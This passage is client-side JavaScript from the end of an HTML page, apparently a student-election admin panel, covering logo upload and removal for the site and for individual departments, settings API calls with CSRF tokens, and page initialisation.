            showToast(data.error || 'Could not delete program.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

// ---------- Logos (SSG site-wide + per-department DSG) ----------
// Both go through the same 2MB client-side check before even reading the
// file (matches the server-side cap in api/settings.php), so an oversized
// image is rejected instantly instead of after a slow base64 round-trip.
const LOGO_MAX_BYTES = 2 * 1024 * 1024;

function handleSsgLogoUpload(evt){
    const file = evt.target.files[0];
    evt.target.value = ''; // allow re-selecting the same file later
    if (!file) return;
    if (file.size > LOGO_MAX_BYTES) { showToast('Logo is too large (max 2MB).', 'error'); return; }
    const reader = new FileReader();
    reader.onload = e => { saveSsgLogo(e.target.result); };
    reader.readAsDataURL(file);
}

async function saveSsgLogo(dataUrl){
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'PUT',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'site_setting', key:'ssg_logo', value: dataUrl})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            addLog(dataUrl ? 'Updated SSG logo' : 'Removed SSG logo');
            showToast(dataUrl ? 'SSG logo saved.' : 'SSG logo removed.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not save the logo.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

async function clearSsgLogo(){
    const confirmed = await showConfirmModal({
        title: 'Remove the SSG logo?',
        message: 'SSG elections will show the placeholder icon instead, until a new logo is uploaded.',
        confirmLabel: 'Remove Logo',
    });
    if (!confirmed) return;
    await saveSsgLogo(null);
}

function handleDeptLogoUpload(evt, code){
    const file = evt.target.files[0];
    evt.target.value = '';
    if (!file) return;
    if (file.size > LOGO_MAX_BYTES) { showToast('Logo is too large (max 2MB).', 'error'); return; }
    const reader = new FileReader();
    reader.onload = e => { saveDeptLogo(code, e.target.result); };
    reader.readAsDataURL(file);
}

async function saveDeptLogo(code, dataUrl){
    try {
        const res = await fetch(SETTINGS_API, {
            method: 'PUT',
            headers: {'Content-Type':'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, type:'department_logo', code, logo: dataUrl})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            addLog(`${dataUrl ? 'Updated' : 'Removed'} logo for department "${code}"`);
            showToast(dataUrl ? 'Department logo saved.' : 'Department logo removed.', 'success');
            await loadSettingsData(true);
            renderSettingsContent();
        } else {
            showToast(data.error || 'Could not save the logo.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}

async function clearDeptLogo(code){
    const confirmed = await showConfirmModal({
        title: 'Remove this department\u2019s logo?',
        message: `Its DSG elections will show the placeholder icon instead, until a new logo is uploaded.`,
        confirmLabel: 'Remove Logo',
    });
    if (!confirmed) return;
    await saveDeptLogo(code, null);
}

// ------------------------------------------------------------------
// INIT
// ------------------------------------------------------------------
window.addEventListener('beforeunload', (e) => {
    if (wizardIsDirty()) {
        e.preventDefault();
        e.returnValue = '';
    }
});

async function init(){
    await loadSettingsData();
    await renderDashboard();
    await loadElectionList();
    await renderStudentList();
    await renderResults();
    renderLogs();
}
init();
</script>
</body>
</html>
